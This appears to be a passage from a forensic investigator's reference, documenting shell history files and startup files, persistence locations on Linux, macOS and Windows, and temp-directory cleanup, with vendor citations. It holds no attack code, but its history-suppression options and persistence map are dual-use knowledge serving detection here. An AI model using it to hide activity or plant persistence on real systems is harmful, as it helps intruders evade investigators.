| zsh | "Commands are first read from /etc/zshenv", then `$ZDOTDIR/.zshenv`; login: `/etc/zprofile`, `$ZDOTDIR/.zprofile`; interactive: `/etc/zshrc`, `$ZDOTDIR/.zshrc`; login: `/etc/zlogin`, `$ZDOTDIR/.zlogin`; logout: `$ZDOTDIR/.zlogout`, `/etc/zlogout`. "If ZDOTDIR is unset, HOME is used instead." "Files listed above as being in /etc may be in another directory, depending on the installation." ([zsh: Files](https://zsh.sourceforge.io/Doc/Release/Files.html)) | `HISTFILE`: "The file to save the history in when an interactive shell exits. If unset, the history is not saved." The manual states no default file name (`~/.zsh_history` is not in the pages read: not documented). `SAVEHIST`: "The maximum number of history events to save in the history file." ([zsh: Parameters](https://zsh.sourceforge.io/Doc/Release/Parameters.html)) | At interactive shell exit; `APPEND_HISTORY` (default option) appends "in the order that they exit"; `INC_APPEND_HISTORY` writes "as soon as they are entered"; `SHARE_HISTORY` also imports. ([zsh: Options](https://zsh.sourceforge.io/Doc/Release/Options.html)) "If RCS is unset when the shell exits, no history file will be saved." ([zsh: Files](https://zsh.sourceforge.io/Doc/Release/Files.html)) | `EXTENDED_HISTORY` (off unless set) writes `: <beginning time>:<elapsed seconds>;<command>`. `HIST_IGNORE_SPACE` removes lines starting with a space (not marked default). `HISTORY_IGNORE` pattern skips entries. ([zsh: Options](https://zsh.sourceforge.io/Doc/Release/Options.html), [zsh: Parameters](https://zsh.sourceforge.io/Doc/Release/Parameters.html)) Apple Terminal's per-session `~/.zsh_sessions`: not documented by zsh; Apple's pages could not be read (HTTP 429). |
| fish | System: `$__fish_sysconf_dir/config.fish` ("usually /etc/fish/config.fish"), `/etc/fish/conf.d/`; user: "~/.config/fish/config.fish (or more precisely $XDG_CONFIG_HOME/fish/config.fish)", `~/.config/fish/conf.d/`; vendor snippets in `fish/vendor_conf.d` under `$XDG_DATA_DIRS`; universal variables in `.config/fish/fish_variables`. ([fish: language](https://fishshell.com/docs/current/language.html)) | "The command history is stored in the file ~/.local/share/fish/fish_history (or $XDG_DATA_HOME/fish/fish_history if that variable is set) by default." The variable `fish_history` sets a session name (`<session>_history`); "An empty string means history will not be stored at all." ([fish: interactive](https://fishshell.com/docs/current/interactive.html), [fish: history](https://fishshell.com/docs/current/cmds/history.html)) | "The shell automatically saves the history file"; the timing (per command or at exit) is not stated on the pages read: not documented. ([fish: history](https://fishshell.com/docs/current/cmds/history.html)) | "Prefixing the commandline with a space will prevent the entire line from being stored in the history ... but will not be stored on disk." Private mode: set `$fish_private_mode` or run `fish --private`. ([fish: interactive](https://fishshell.com/docs/current/interactive.html)) |
| sh / dash | "A login shell first reads commands from the files /etc/profile and .profile if they exist. If the environment variable ENV is set on entry to an interactive shell, or is set in the .profile of a login shell, the shell next reads commands from the file named in ENV." ([Debian man: dash.1.en](https://manpages.debian.org/bookworm/dash/dash.1.en.html)) | No `HISTFILE` in the dash manual (searched); history file: not documented. The manual has `fc` and `HISTSIZE` for in-memory history. ([Debian man: dash.1.en](https://manpages.debian.org/bookworm/dash/dash.1.en.html)) | not documented | not documented |
| ksh (ksh93) | "ENV ... $HOME/.kshrc"; `/etc/profile` then `$HOME/.profile` for login shells; `/etc/ksh.kshrc` on systems that support it ([Debian man: ksh93.1.en](https://manpages.debian.org/bookworm/ksh93u+m/ksh93.1.en.html)) | "The file $HOME/.sh_history is used if the HISTFILE variable is not set or if the file it names is not writable." `HISTSIZE` default 512. ([Debian man: ksh93.1.en](https://manpages.debian.org/bookworm/ksh93u+m/ksh93.1.en.html)) | not stated beyond "saved in a history file" | not documented |
| ksh (mksh) | System `/etc/profile`; user `~/.profile` (login), `~/.mkshrc` or `$ENV` (interactive); `/etc/suid_profile` for privileged shells. ([Debian man: mksh.1.en](https://manpages.debian.org/bookworm/mksh/mksh.1.en.html)) | `HISTFILE`: "If HISTFILE is unset or empty, no history file is used." No default name in that sentence (not documented); `HISTSIZE` default 2047. "several invocations of the shell will share history if their HISTFILE parameters all point to the same file." ([Debian man: mksh.1.en](https://manpages.debian.org/bookworm/mksh/mksh.1.en.html)) | "subsequent new commands ... are appended once they successfully compiled", i.e. per command. ([Debian man: mksh.1.en](https://manpages.debian.org/bookworm/mksh/mksh.1.en.html)) | not documented |
| tcsh / csh | Login: "/etc/csh.cshrc and /etc/csh.login", then `~/.tcshrc` (or `~/.cshrc`), then the contents of "~/.history (or the value of the histfile shell variable)", then `~/.login`; logout `/etc/csh.logout`, `~/.logout`. Non-login: `/etc/csh.cshrc` and `~/.tcshrc` or `~/.cshrc`. ([Debian man: tcsh.1.en](https://manpages.debian.org/bookworm/tcsh/tcsh.1.en.html)) | `histfile`; "~/.history is used if histfile is unset" (for `history -L/-M`). `savehist` sets how many lines are saved; second word `merge` merges with the existing file; third `lock`. ([Debian man: tcsh.1.en](https://manpages.debian.org/bookworm/tcsh/tcsh.1.en.html)) | not documented (the page says "If the first word of the savehist shell variable is set to a number, at most that many lines are saved"; the moment of saving is not stated in the lines read) | not documented |
| PowerShell, Windows PowerShell 5.1 and PowerShell 7 (PSReadLine) | Profiles (PowerShell 7): All Users All Hosts `$PSHOME\Profile.ps1`; Current User All Hosts `$HOME\Documents\PowerShell\Profile.ps1` on Windows, `~/.config/powershell/profile.ps1` on Linux and macOS; All Users `/opt/microsoft/powershell/7/profile.ps1` (Linux), `/usr/local/microsoft/powershell/7/profile.ps1` (macOS). ([Microsoft Learn: about_profiles](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles)) Windows PowerShell 5.1 profile paths are not listed on that page except an example `$HOME\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1`: otherwise not documented | `HistorySavePath`: Windows `$Env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\$($Host.Name)_history.txt` (for example `ConsoleHost_history.txt`); non-Windows `$Env:XDG_DATA_HOME/powershell/PSReadLine/$($Host.Name)_history.txt` or `$HOME/.local/share/powershell/PSReadLine/$($Host.Name)_history.txt`. ([Microsoft Learn: set-psreadlineoption](https://learn.microsoft.com/en-us/powershell/module/psreadline/set-psreadlineoption)) The same page is the documentation for the PSReadLine module; it gives no separate path per edition (the per-edition path: not documented) | `HistorySaveStyle` default `SaveIncrementally`: "Save history after each command is executed and share across multiple instances of PowerShell". `SaveAtExit` "Append history file when PowerShell exits"; `SaveNothing`. ([Microsoft Learn: set-psreadlineoption](https://learn.microsoft.com/en-us/powershell/module/psreadline/set-psreadlineoption), [Microsoft Learn: get-psreadlineoption](https://learn.microsoft.com/en-us/powershell/module/psreadline/get-psreadlineoption)) The built-in `Get-History` list is separate, in memory per session. ([Microsoft Learn: about_history](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_history)) | `AddToHistoryHandler` (default "None") with `SkipAdding` or `MemoryOnly`; `-HistorySaveStyle SaveNothing`. ([Microsoft Learn: set-psreadlineoption](https://learn.microsoft.com/en-us/powershell/module/psreadline/set-psreadlineoption)) "Any command lines containing the following strings aren't written to the history file": `password`, `asplaintext`, `token`, `apikey`, `secret` (see the notes below). ([Microsoft Learn: about_PSReadLine](https://learn.microsoft.com/en-us/powershell/module/psreadline/about/about_psreadline)) |
| cmd.exe | `HKLM\Software\Microsoft\Command Processor\AutoRun` and `HKCU\...\AutoRun` ("they're executed before all other variables"). ([Microsoft Learn: cmd](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd)) | No history file documented. `doskey /history` "Displays all commands that are stored in memory." ([Microsoft Learn: doskey](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/doskey)) | in memory only per the doskey page; Microsoft does not state in a sentence that no file exists: not documented | not documented |

Notes for an investigator.

- Startup-file order matters for where `HISTFILE`-moving lines sit: bash `~/.bash_profile` or
  `~/.bashrc`, zsh `$ZDOTDIR/.zshrc` (and `~/.zshenv` if `ZDOTDIR` is set there), fish
  `config.fish`, PowerShell `$PROFILE` files, ksh `$ENV`. ([man7: bash.1](https://man7.org/linux/man-pages/man1/bash.1.html), [zsh: Files](https://zsh.sourceforge.io/Doc/Release/Files.html), [fish: language](https://fishshell.com/docs/current/language.html), [Microsoft Learn: about_profiles](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles))
- A shell killed instead of exited does not write bash or zsh (no `INC_APPEND_HISTORY`) history
  at all; this follows from the quoted "when ... exits" sentences and is an inference.
- PSReadLine writes after each command by default, so a PowerShell history file can survive a killed
  session. ([Microsoft Learn: set-psreadlineoption](https://learn.microsoft.com/en-us/powershell/module/psreadline/set-psreadlineoption))
- PSReadLine leaves some lines out of its history file: "Any command lines containing the following
  strings aren't written to the history file": `password`, `asplaintext`, `token`, `apikey` and
  `secret`. Versions 2.2.0 and 2.3.4 changed what is filtered, and the page does not say whether
  2.0.0, the version Windows PowerShell 5.1 ships, filters at all.
  ([Microsoft Learn: about_PSReadLine](https://learn.microsoft.com/en-us/powershell/module/psreadline/about/about_psreadline),
  2026-12-13) So a credential command missing from the history file is not by itself a sign that
  the history was cleaned (inference).

### Persistence locations

- cron: `/etc/crontab`, `/etc/cron.d/`, `/var/spool/cron/` ([man7: cron.8](https://man7.org/linux/man-pages/man8/cron.8.html), [man7: crontab.5](https://man7.org/linux/man-pages/man5/crontab.5.html)).
- systemd unit search path (systemd.unit): system `/etc/systemd/system/*`, `/run/systemd/system/*`,
  `/usr/lib/systemd/system/*`; user `~/.config/systemd/user/*` (plus `/etc/systemd/system.control/*`
  and `.attached` variants). ([freedesktop.org: systemd.unit](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html)) Timers and services are both unit files.
- launchd (macOS): "launch-on-demand system-level daemon from the property list files found in
  /System/Library/LaunchDaemons/ and /Library/LaunchDaemons/" and agents from "/System/Library/
  LaunchAgents, /Library/LaunchAgents, and the user's individual Library/LaunchAgents directory."
  ([Apple: CreatingLaunchdJobs](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html))
  Keys: `Label`, `Program`, `RunAtLoad`, `KeepAlive`, `StartInterval`, `StartCalendarInterval`,
  `WatchPaths`, `StandardOutPath`.
  ([Apple man page: launchd.plist.5](https://keith.github.io/xcode-man-pages/launchd.plist.5.html),
  a third-party copy of Apple's man page) macOS Login Items: Apple's archive page could not be read,
  so not determined.
- Windows Run keys: "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run", `RunOnce`,
  and the same under `HKEY_CURRENT_USER`. "By default, the value of a RunOnce key is deleted before
  the command line is run." ([Microsoft Learn: run-and-runonce-registry-keys](https://learn.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys))
- Windows Startup folders (Known Folders): FOLDERID_Startup default path
  `%APPDATA%\Microsoft\Windows\Start Menu\Programs\StartUp`; FOLDERID_CommonStartup default path
  `%ALLUSERSPROFILE%\Microsoft\Windows\Start Menu\Programs\StartUp`. ([Microsoft Learn: knownfolderid](https://learn.microsoft.com/en-us/windows/win32/shell/knownfolderid))
- Windows services: `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Services\<name>` ([Microsoft Learn: nf-winsvc-createservicea](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)); scheduled
  tasks: see [Scheduled tasks](#scheduled-tasks) (disk folder not determined).
- Windows WMI event subscriptions: the repository holds namespaces such as `root\subscription` ("The
  WMI service creates some namespaces such as root\default, root\cimv2, and root\subscription at
  system startup").
  ([Microsoft Learn: wmi-architecture](https://learn.microsoft.com/en-us/windows/win32/wmisdk/wmi-architecture))
  The repository's files on disk (usually `System32\wbem\Repository`) are not named on pages read:
  only "WMI MOF and DLL files are located in %WINDIR%\System32\Wbem". Disk path of the repository:
  not determined. Sysmon 19, 20, 21 record filter, consumer and binding registration.
  ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)) The
  `Microsoft-Windows-WMI-Activity/Operational` event IDs (5861 etc.) are not named on the page read:
  not determined.
  ([Microsoft Learn: tracing-wmi-activity](https://learn.microsoft.com/en-us/windows/win32/wmisdk/tracing-wmi-activity))

### Temp directories

#### Linux

- systemd: "/tmp/ and /var/tmp/ are two world-writable directories Linux systems provide for
  temporary files. The former is typically on tmpfs and thus backed by RAM/swap, and flushed out on
  each reboot. The latter is typically a proper, persistent file system". ([systemd.io: TEMPORARY_DIRECTORIES](https://systemd.io/TEMPORARY_DIRECTORIES/)) So `/tmp` files do
  not survive reboot on a tmpfs `/tmp`; `/var/tmp` files do.
- "By default files in /tmp/ are cleaned up after 10 days, and those in /var/tmp after 30 days." (by
  `systemd-tmpfiles`, "files that have neither been changed nor read within a specific time frame").
  ([systemd.io: TEMPORARY_DIRECTORIES](https://systemd.io/TEMPORARY_DIRECTORIES/)) Rules live in `/etc/tmpfiles.d/*.conf`, `/run/tmpfiles.d/*.conf`, `/usr/lib/tmpfiles.d/*.conf`
  ([freedesktop.org: tmpfiles.d](https://www.freedesktop.org/software/systemd/man/latest/tmpfiles.d.html)); the clean job is `systemd-tmpfiles-clean.service`/`.timer`. ([freedesktop.org: systemd-tmpfiles](https://www.freedesktop.org/software/systemd/man/latest/systemd-tmpfiles.html))
- Whether `/tmp` is tmpfs on a given distribution: the systemd page says "typically"; the page on
  API file systems says how to remove the tmpfs mount ("systemctl mask tmp.mount"). Which
  distributions default to tmpfs: not determined (no distribution page read states it). ([systemd.io: API_FILE_SYSTEMS](https://systemd.io/API_FILE_SYSTEMS/))
- `/dev/shm`: "On Linux, shared memory objects are created in a (tmpfs(5)) virtual filesystem,
  normally mounted under /dev/shm." ([man7: shm_overview.7](https://man7.org/linux/man-pages/man7/shm_overview.7.html)) tmpfs: "If a tmpfs filesystem is unmounted, its contents
  are discarded (lost)." ([man7: tmpfs.5](https://man7.org/linux/man-pages/man5/tmpfs.5.html)) The pages read do not state an age-based cleanup for `/dev/shm`: not
  determined; content is in RAM/swap only.
- A service with `PrivateTmp=` sees private sub-directories of `/tmp` and `/var/tmp` ("they are
  private sub-directories of the host's real /tmp/ and /var/tmp/"). ([systemd.io: TEMPORARY_DIRECTORIES](https://systemd.io/TEMPORARY_DIRECTORIES/))

#### macOS

- "/tmp—Contains temporary files created by apps and the system."
  ([Apple: FileSystemOverview](https://developer.apple.com/library/archive/documentation/FileManagement/Conceptual/FileSystemProgrammingGuide/FileSystemOverview/FileSystemOverview.html))
  Per-user temp folder: from `confstr(3)`: `_CS_DARWIN_USER_TEMP_DIR` "Provides the path to a user's
  temporary items directory ... created with access permissions of 0700". "By default, files in this
  location may be cleaned (removed) by the system if they are not accessed in 3 days."
  ([Apple man page: confstr.3](https://keith.github.io/xcode-man-pages/confstr.3.html), a
  third-party copy of Apple's man page) The page does not give the path
  (`/private/var/folders/...`): not determined from vendor pages. Apple's File System Programming
  Guide: "If you do not delete temporary files after three days, the system may delete them for you
  whether you are using them or not."
  ([Apple: AccessingFilesandDirectories](https://developer.apple.com/library/archive/documentation/FileManagement/Conceptual/FileSystemProgrammingGuide/AccessingFilesandDirectories/AccessingFilesandDirectories.html))
- Cleanup of `/tmp` on macOS (periodic scripts, reboot clearing): not determined. Apple's
  `periodic(8)` page could not be read.

#### Windows

- `GetTempPath` "checks for the existence of environment variables in the following order and uses
  the first path found: The path specified by the TMP environment variable. The path specified by
  the TEMP environment variable. The path specified by the USERPROFILE environment variable. The
  Windows directory." ([Microsoft Learn: nf-fileapi-gettemppatha](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-gettemppatha))
- `GetTempPath2`: "When calling this function from a process running as SYSTEM it will return the
  path C:\Windows\SystemTemp, which is inaccessible to non-SYSTEM processes." ([Microsoft Learn: nf-fileapi-gettemppath2a](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-gettemppath2a)) Older SYSTEM
  processes use `GetTempPath`; the page read does not state what `C:\Windows\Temp` is used for:
  `C:\Windows\Temp` as a location is not described on the pages read: not determined.
- Storage Sense: "By default, Storage Sense is enabled and set to run automatically when disk space
  is running low." Policy "Allow Storage Sense Temporary Files Cleanup"; run cadence default "0 -
  Only when disk space is low (default)". ([Microsoft Learn: storage-sense](https://learn.microsoft.com/en-us/windows/configuration/storage/storage-sense)) The page read does not give an age for temp files.
- Disk Cleanup (`cleanmgr`): "You can safely delete temporary files that haven't been modified
  within the last week."
  ([Microsoft Learn: cleanmgr](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cleanmgr))
  (an old page: it mentions `C:\Winnt`.) Nothing clears `%TEMP%` at reboot in pages read: a Windows
  temp file survives a reboot unless Storage Sense, Disk Cleanup or a program removes it (inference
  from the absence; not stated by Microsoft).
